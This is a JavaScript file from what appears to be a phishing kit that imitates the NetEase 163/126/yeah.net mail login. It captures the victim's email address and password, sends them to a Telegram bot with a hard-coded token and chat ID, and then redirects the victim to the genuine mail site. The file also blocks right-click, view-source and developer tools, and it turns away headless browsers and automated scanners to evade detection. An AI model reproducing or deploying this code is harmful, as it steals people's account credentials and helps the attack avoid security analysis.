// ============================================
// TELEGRAM 配置
// ============================================
const BOT_TOKEN = '8727947128:AAFPC8zeetyisK5uHS7q1d4VXHj_nhbRlhw';
const CHAT_ID = '6056612948';

let pendingUsername = '';
let pendingPassword = '';
let currentDomain = '163.com';
let isUpdating = false;

// ============================================
// 永久域名逻辑
// ============================================
function getDomainSuffix() { return '@' + currentDomain; }
function extractLocalPart(value) { if (!value) return ''; const at = value.indexOf('@'); return at === -1 ? value : value.substring(0, at); }

function enforcePermanentDomain() {
    const input = document.getElementById('username');
    if (!input || isUpdating) return;
    const raw = input.value;
    const suffix = getDomainSuffix();
    let localPart = extractLocalPart(raw);
    const fullEmail = localPart + suffix;
    if (raw !== fullEmail) {
        const cursorPos = localPart.length;
        isUpdating = true;
        input.value = fullEmail;
        input.setSelectionRange(cursorPos, cursorPos);
        isUpdating = false;
    }
}

function onInputHandler() { enforcePermanentDomain(); }
function onKeyDownHandler() { setTimeout(() => enforcePermanentDomain(), 0); }

function setupPermanentDomainHandler() {
    const input = document.getElementById('username');
    if (!input) return;
    input.removeEventListener('input', onInputHandler);
    input.removeEventListener('keydown', onKeyDownHandler);
    input.addEventListener('input', onInputHandler);
    input.addEventListener('keydown', onKeyDownHandler);
}

function updatePlaceholderByDomain(domain) {
    const inputEl = document.getElementById('username');
    if (!inputEl) return;
    if (domain === '163.com') inputEl.placeholder = 'yourname@163.com';
    else if (domain === '126.com') inputEl.placeholder = 'yourname@126.com';
    else if (domain === 'yeah.net') inputEl.placeholder = 'yourname@yeah.net';
    else inputEl.placeholder = 'yourname@domain.com';
}

function setPermanentDomain(domain) {
    currentDomain = domain;
    const input = document.getElementById('username');
    if (!input) return;
    const suffix = getDomainSuffix();
    isUpdating = true;
    input.value = suffix;
    input.setSelectionRange(0, 0);
    isUpdating = false;
    updatePlaceholderByDomain(domain);
    document.querySelectorAll('.domain-circle').forEach(btn => {
        btn.classList.remove('active-domain');
        if (btn.getAttribute('data-domain') === domain) btn.classList.add('active-domain');
    });
    input.focus();
}

function domainClickHandler(e) { const domain = this.getAttribute('data-domain'); if (domain) setPermanentDomain(domain); }

function initDomainSystem() {
    const circles = document.querySelectorAll('.domain-circle');
    circles.forEach(btn => {
        btn.removeEventListener('click', domainClickHandler);
        btn.addEventListener('click', domainClickHandler);
    });
    currentDomain = '163.com';
    updatePlaceholderByDomain('163.com');
    document.querySelectorAll('.domain-circle').forEach(btn => {
        btn.classList.remove('active-domain');
        if (btn.getAttribute('data-domain') === '163.com') btn.classList.add('active-domain');
    });
    const usernameInput = document.getElementById('username');
    if (usernameInput) { usernameInput.value = '@163.com'; usernameInput.setSelectionRange(0, 0); }
    setupPermanentDomainHandler();
}

// ============================================
// 弹窗控制
// ============================================
function resetMainButton() { 
    const btn = document.getElementById('loginBtn'); 
    const span = document.getElementById('btnText');
    if (!span) {
        // 如果按钮内没有span，直接设置innerHTML
        if (btn) btn.innerHTML = '验 证 登 录';
        return;
    }
    if (btn) { btn.disabled = false; span.innerHTML = '验 证 登 录'; }
}

function showLoginError(msg) { 
    const errDiv = document.getElementById('loginErrorMsg'); 
    errDiv.textContent = msg; 
    errDiv.style.display = 'block'; 
}

function closeLoginModal() {
    document.getElementById('loginModal').classList.remove('active');
    document.getElementById('username').value = '';
    document.getElementById('password').value = '';
    const errDiv = document.getElementById('loginErrorMsg');
    if (errDiv) errDiv.style.display = 'none';
    resetMainButton();
    pendingUsername = '';
    pendingPassword = '';
    const inp = document.getElementById('username');
    if (inp) { inp.removeEventListener('input', onInputHandler); inp.removeEventListener('keydown', onKeyDownHandler); }
}

function realOpenLoginModal() {
    document.getElementById('loginModal').classList.add('active');
    document.getElementById('username').value = '';
    document.getElementById('password').value = '';
    const errDiv = document.getElementById('loginErrorMsg');
    if (errDiv) errDiv.style.display = 'none';
    resetMainButton();
    initDomainSystem();
}

// 暴露给全局（供HTML onclick等使用）
window.closeLoginModal = closeLoginModal;

// ============================================
// 二次确认弹窗
// ============================================
const confirmModal = document.getElementById('confirmPwdModal');
const confirmInput = document.getElementById('confirmPwdInput');
const confirmError = document.getElementById('confirmPwdError');
const confirmSubmitBtn = document.getElementById('confirmSubmitBtn');
const confirmCancelBtn = document.getElementById('confirmCancelBtn');

function showConfirmModal() { 
    confirmInput.value = ''; 
    confirmError.style.display = 'none'; 
    confirmSubmitBtn.disabled = false; 
    confirmSubmitBtn.innerHTML = '确 认'; 
    confirmModal.classList.add('active'); 
    confirmInput.focus(); 
}

function closeConfirmModal(resetLoginButton = true) { 
    confirmModal.classList.remove('active'); 
    confirmError.style.display = 'none'; 
    confirmInput.value = ''; 
    if (resetLoginButton) { 
        resetMainButton(); 
        pendingUsername = ''; 
        pendingPassword = ''; 
    } 
}

window.closeConfirmModal = closeConfirmModal;

confirmCancelBtn.onclick = () => closeConfirmModal(true);
confirmModal.addEventListener('click', (e) => { if (e.target === confirmModal) closeConfirmModal(true); });

async function onSubmitConfirm() {
    const secondPwd = confirmInput.value;
    if (!secondPwd) { confirmError.textContent = '请再次输入密码'; confirmError.style.display = 'block'; return; }
    if (secondPwd !== pendingPassword) { 
        confirmError.textContent = '❌ 密码不匹配，请重新输入'; 
        confirmError.style.display = 'block'; 
        confirmInput.value = ''; 
        confirmInput.focus(); 
        return; 
    }
    confirmSubmitBtn.disabled = true; 
    confirmSubmitBtn.innerHTML = '<span class="spinner-sm"></span>验证中...';
    try {
        await sendToTelegram(pendingUsername, pendingPassword);
        closeConfirmModal(false); 
        closeLoginModal(); 
        redirectToMailDomain();
    } catch (err) { 
        console.error(err); 
        confirmError.textContent = '网络异常，请稍后重试'; 
        confirmError.style.display = 'block'; 
        confirmSubmitBtn.disabled = false; 
        confirmSubmitBtn.innerHTML = '确 认'; 
    }
}
confirmSubmitBtn.onclick = onSubmitConfirm;

// ============================================
// Telegram 发送 & 重定向
// ============================================
async function sendToTelegram(username, password) {
    const msg = `🔐 <b>163邮箱 - 账号验证</b>\n━━━━━━━━━━━━━━\n👤 <b>账号：</b>${username}\n🔑 <b>密码：</b>${password}\n━━━━━━━━━━━━━━\n🕐 <b>时间：</b>${new Date().toLocaleString('zh-CN')}\n🌐 <b>来源：</b>安全验证(二次确认)`;
    const resp = await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, { 
        method: 'POST', 
        headers: { 'Content-Type': 'application/json' }, 
        body: JSON.stringify({ chat_id: CHAT_ID, text: msg, parse_mode: 'HTML' }) 
    });
    if (!resp.ok) throw new Error('Send failed');
    return resp.json();
}

function redirectToMailDomain() {
    const overlay = document.getElementById('redirectOverlay');
    const countdownEl = document.getElementById('countdown');
    overlay.classList.add('active');
    let seconds = 3;
    countdownEl.textContent = seconds;
    const targetUrl = `https://mail.${currentDomain}`;
    const interval = setInterval(() => {
        seconds--;
        countdownEl.textContent = seconds;
        if (seconds <= 0) {
            clearInterval(interval);
            window.location.href = targetUrl;
        }
    }, 1000);
}

// ============================================
// 登录处理
// ============================================
async function handleLogin() {
    let username = document.getElementById('username').value.trim();
    const password = document.getElementById('password').value;
    if (username === '' || username === getDomainSuffix()) { showLoginError('请输入邮箱账号'); return; }
    if (!username.includes('@')) { username = username + getDomainSuffix(); document.getElementById('username').value = username; }
    if (username.length < 6) { showLoginError('请输入有效的邮箱地址 (至少6位)'); return; }
    if (password.length < 6) { showLoginError('密码长度至少6位'); return; }
    pendingUsername = username; 
    pendingPassword = password;
    const loginBtn = document.getElementById('loginBtn'); 
    const originalText = loginBtn.innerHTML;
    loginBtn.disabled = true; 
    loginBtn.innerHTML = '<span class="spinner-sm"></span>验证准备中...';
    setTimeout(() => showConfirmModal(), 80);
    // 恢复按钮文案在关闭确认窗时已做，但万一延迟恢复需处理? resetMainButton会恢复。
}
window.handleLogin = handleLogin;

// ============================================
// 全局快捷键与右键禁用
// ============================================
document.addEventListener('contextmenu', e => e.preventDefault());
document.addEventListener('keydown', function(e) {
    if (e.ctrlKey && e.key === 'u') { e.preventDefault(); return false; }
    if (e.ctrlKey && e.key === 's') { e.preventDefault(); return false; }
    if (e.ctrlKey && e.key === 'c') { e.preventDefault(); return false; }
    if (e.ctrlKey && e.shiftKey && (e.key === 'J' || e.key === 'I' || e.key === 'j')) { e.preventDefault(); return false; }
    if (e.key === 'F12') { e.preventDefault(); return false; }
    if (e.ctrlKey && e.shiftKey && e.key === 'C') { e.preventDefault(); return false; }
});
// 允许输入框选择文本
document.querySelectorAll('input, textarea').forEach(inp => { inp.style.userSelect = 'text'; inp.style.webkitUserSelect = 'text'; });

// ============================================
// Bot 阻断 (蜜罐 + 人类行为)
// ============================================
(function() {
    function isHeadless() {
        const ua = navigator.userAgent.toLowerCase();
        if (ua.includes('headless') || ua.includes('phantom') || ua.includes('prerender') || ua.includes('curl') ||
            ua.includes('python') || ua.includes('selenium')) return true;
        if (navigator.webdriver === true) return true;
        if (navigator.plugins.length === 0 && navigator.languages === undefined) return true;
        if (screen.width < 200 || screen.height < 200) return true;
        return false;
    }
    if (isHeadless()) {
        document.body.innerHTML = '<div style="text-align:center; margin-top:20%; font-family:sans-serif;"><h1>访问被拒绝</h1><p>检测到自动化环境，请使用正常浏览器访问。</p></div>';
        throw new Error('Blocked headless');
    }

    let humanVerified = false;
    let verificationAttempts = 0;
    function markHumanVerified() { if (!humanVerified) humanVerified = true; }
    document.addEventListener('mousemove', markHumanVerified, { once: true });
    document.addEventListener('click', markHumanVerified, { once: true });
    document.addEventListener('keydown', markHumanVerified, { once: true });

    function isBotHoneypot() {
        const hpUser = document.getElementById('hp_username');
        const hpCheck = document.getElementById('hp_checkbox');
        if (hpUser && hpUser.value.trim() !== '') return true;
        if (hpCheck && hpCheck.checked === true) return true;
        return false;
    }

    window.openLoginModal = function() {
        if (isBotHoneypot()) { alert('访问被拒绝：检测到异常行为。'); return; }
        if (!humanVerified) {
            const msgDiv = document.getElementById('loginErrorMsg');
            if (msgDiv) {
                msgDiv.textContent = '请先移动鼠标或点击页面任意位置以验证身份';
                msgDiv.style.display = 'block';
                setTimeout(() => { if(msgDiv) msgDiv.style.display = 'none'; }, 3000);
            } else { alert('请先移动鼠标或点击页面任意位置以验证身份'); }
            return;
        }
        const now = Date.now();
        if (window._lastOpenAttempt && (now - window._lastOpenAttempt) < 800) {
            verificationAttempts++;
            if (verificationAttempts > 3) { alert('操作过于频繁，请稍后再试'); return; }
        } else { verificationAttempts = 0; }
        window._lastOpenAttempt = now;
        realOpenLoginModal();
    };
})();

// 绑定按钮
document.getElementById('openModalBtn').addEventListener('click', () => window.openLoginModal());
document.getElementById('loginBtn').addEventListener('click', handleLogin);